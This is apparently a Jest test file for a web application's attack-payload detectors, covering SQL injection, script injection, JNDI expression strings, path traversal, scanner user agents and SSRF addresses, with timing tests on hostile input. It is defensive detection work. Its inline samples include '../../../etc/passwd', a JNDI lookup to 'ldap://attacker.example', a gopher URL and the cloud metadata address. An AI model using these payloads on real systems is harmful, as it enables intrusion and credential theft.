/**
 * @jest-environment node
 *
 * UB-6b: the payload matchers. The corpus gates of design v1.2 §18.2 (no hit on legitimate
 * input, at least 95 % of the attack samples per rule) and linear time on hostile input.
 */

import {
  matchPayload,
  type PayloadSource,
} from '@/lib/security/user-ban/matchers';

import {
  ADDRESS_ATTACKS,
  CALLBACK_ATTACKS,
  EXPRESSION_ATTACKS,
  SCANNER_USER_AGENTS,
  SCRIPT_ATTACKS,
  SQL_ATTACKS,
  TRAVERSAL_ATTACKS,
} from './corpus/attacks';
import {
  LEGITIMATE_ADDRESSES,
  LEGITIMATE_FILE_FIELDS,
  LEGITIMATE_PATHS,
  LEGITIMATE_TEXT,
  LEGITIMATE_USER_AGENTS,
} from './corpus/legitimate';

const hits = (value: string, source: PayloadSource, field?: string): string[] =>
  matchPayload(value, source, field).map((match) => match.ruleId);

describe('legitimate input is never matched', () => {
  const places: Array<[PayloadSource, string | undefined]> = [
    ['body', 'body.note'],
    ['query', 'query.q'],
  ];

  it.each(places)('text in a %s value', (source, field) => {
    const wrong = LEGITIMATE_TEXT.filter(
      (value) => hits(value, source, field).length > 0
    );
    expect(wrong).toEqual([]);
  });

  it('browser and library user agents', () => {
    const wrong = LEGITIMATE_USER_AGENTS.filter(
      (value) => hits(value, 'userAgent').length > 0
    );
    expect(wrong).toEqual([]);
  });

  it('request paths', () => {
    const wrong = LEGITIMATE_PATHS.filter(
      (value) => hits(value, 'path').length > 0
    );
    expect(wrong).toEqual([]);
  });

  it('file and key fields', () => {
    const wrong = LEGITIMATE_FILE_FIELDS.filter(
      (value) => hits(value, 'body', 'body.fileName').length > 0
    );
    expect(wrong).toEqual([]);
  });
});

describe('at least 95 % of the attack corpus is matched, per rule', () => {
  const corpora: Array<
    [string, string, readonly string[], PayloadSource, string | undefined]
  > = [
    ['UB-INJ-001', 'SQL', SQL_ATTACKS, 'body', 'body.q'],
    ['UB-INJ-001', 'SQL', SQL_ATTACKS, 'query', 'query.q'],
    ['UB-INJ-003', 'script', SCRIPT_ATTACKS, 'body', 'body.q'],
    ['UB-INJ-003', 'script', SCRIPT_ATTACKS, 'query', 'query.q'],
    ['UB-INJ-004', 'expression', EXPRESSION_ATTACKS, 'body', 'body.q'],
    ['UB-INJ-004', 'expression', EXPRESSION_ATTACKS, 'query', 'query.q'],
    ['UB-INJ-005', 'traversal', TRAVERSAL_ATTACKS, 'query', 'query.file'],
    ['UB-INJ-005', 'traversal', TRAVERSAL_ATTACKS, 'body', 'body.fileName'],
    ['UB-INJ-007', 'scanner', SCANNER_USER_AGENTS, 'userAgent', undefined],
    ['UB-INJ-007', 'callback', CALLBACK_ATTACKS, 'body', 'body.url'],
  ];

  it.each(corpora)(
    '%s: %s samples (%#)',
    (ruleId, _name, corpus, source, field) => {
      const missed = corpus.filter(
        (value) => !hits(value, source, field).includes(ruleId)
      );
      expect(missed.length).toBeLessThanOrEqual(
        Math.floor(corpus.length * 0.05)
      );
    }
  );
});

describe('where a rule applies', () => {
  it('needs a traversal to reach a sensitive target in free text', () => {
    expect(hits('see ../../notes/plan.md', 'body', 'body.note')).toEqual([]);
    expect(hits('../../../etc/passwd', 'body', 'body.note')).toContain(
      'UB-INJ-005'
    );
  });

  it('treats a doubled traversal in a path or file field as enough', () => {
    expect(hits('../../config', 'query', 'query.template')).toContain(
      'UB-INJ-005'
    );
    expect(hits('/api/files/..%2f..%2fconfig', 'path')).toContain('UB-INJ-005');
  });

  it('takes a scanner name from the user agent only', () => {
    expect(hits('I tested it with sqlmap and nikto', 'body', 'body.n')).toEqual(
      []
    );
  });

  it('finds a JNDI string in a user agent', () => {
    expect(hits('${jndi:ldap://attacker.example/a}', 'userAgent')).toContain(
      'UB-INJ-004'
    );
  });

  it('reports each rule at most once for a value', () => {
    const found = hits("' OR 1=1--<script>alert(1)</script>", 'body', 'body.q');
    expect(found.sort()).toEqual(['UB-INJ-001', 'UB-INJ-003']);
  });

  it('gives a match class and an extract of what was sent', () => {
    const [match] = matchPayload("' UNION SELECT 1,2,3 --", 'body', 'body.q');
    expect(match).toEqual({
      ruleId: 'UB-INJ-001',
      matchClass: 'sqli.union',
      extract: "' UNION SELECT 1,2,3 --",
    });
  });

  it('takes the extract from around the match in a long value', () => {
    const value = `${'harmless words '.repeat(500)}<script>alert(1)</script>`;
    const [match] = matchPayload(value, 'body', 'body.q');
    expect(match!.extract.length).toBeLessThanOrEqual(200);
    expect(match!.extract).toContain('<script>alert(1)</script>');
  });
});

describe('an address in a field named for one (UB-INJ-006)', () => {
  const FIELDS = [
    'body.url',
    'body.avatarUrl',
    'body.socialChannelUrls[1]',
    'body.redirect_uri',
    'body.profile.website',
    'body.webhook',
    'body.link',
    'body.coverImage',
    'body.avatar',
    'body.callback',
    'body.items[0].redirect',
    'query.callbackUrl',
  ];
  const METADATA = 'http://169.254.169.254/latest/meta-data/';

  it.each(FIELDS)('is read in %s', (field) => {
    const source = field.startsWith('query') ? 'query' : 'body';
    expect(hits(METADATA, source, field)).toEqual(['UB-INJ-006']);
  });

  it.each([
    'body.note',
    'body.name',
    'body.urls[0].label',
    'body.image.alt',
    'body.callbackName',
    'body.redirected',
  ])('is not read in %s', (field) => {
    expect(hits(METADATA, 'body', field)).toEqual([]);
  });

  it('is not read in a path or a user agent', () => {
    expect(hits(METADATA, 'path', 'path')).toEqual([]);
    expect(hits(METADATA, 'userAgent', 'header.user-agent')).toEqual([]);
  });

  it('matches every internal target', () => {
    const missed = ADDRESS_ATTACKS.filter(
      (value) => !hits(value, 'body', 'body.url').includes('UB-INJ-006')
    );
    expect(missed).toEqual([]);
  });

  it('matches no ordinary address', () => {
    const wrong = LEGITIMATE_ADDRESSES.flatMap((value) => [
      ...(hits(value, 'body', 'body.url').length ? [value] : []),
      ...(hits(value, 'query', 'query.redirect').length ? [value] : []),
    ]);
    expect(wrong).toEqual([]);
  });

  it('says whether the scheme or the host is the trouble', () => {
    const classOf = (value: string): string | undefined =>
      matchPayload(value, 'body', 'body.url')[0]?.matchClass;

    expect(classOf('gopher://attacker.example/x')).toBe('ssrf.scheme');
    expect(classOf('http://10.1.2.3/')).toBe('ssrf.internal');
  });
});

describe('time', () => {
  const SIZE = 64 * 1024;
  const fill = (unit: string): string =>
    unit.repeat(Math.ceil(SIZE / unit.length)).slice(0, SIZE);

  const HOSTILE = [
    "' or ",
    "' or 1=1 ",
    '1; drop ',
    'union select ',
    'sleep(',
    "select '",
    '<',
    '<a ',
    '<a onxxx ',
    "' on",
    '{{',
    '${',
    '${${',
    '/*',
    '*/',
    '../',
    '..\\',
    '....//',
    '%',
    '%25',
    '; ',
    '| ',
    '&& curl ',
    'curl x ',
    'javascript:',
    ' ',
    '\n',
    'a.',
    '-',
    '1,',
    '\\',
    '(',
    'a',
    '1',
    'x=',
    '//',
    'a://',
    'http://[',
    'http://1.',
  ].map((unit) => [unit, fill(unit)] as const);

  const sources: Array<[PayloadSource, string | undefined]> = [
    ['body', 'body.fileName'],
    ['userAgent', undefined],
    ['body', 'body.url'],
  ];

  it.each(HOSTILE)('64 KB of %j is matched in under 50 ms', (_unit, value) => {
    for (const [source, field] of sources) {
      // The best of three: a pause of the test machine is not the matcher's time.
      let best = Number.POSITIVE_INFINITY;
      for (let run = 0; run < 3; run += 1) {
        const start = performance.now();
        matchPayload(value, source, field);
        best = Math.min(best, performance.now() - start);
      }
      expect(best).toBeLessThan(50);
    }
  });
});
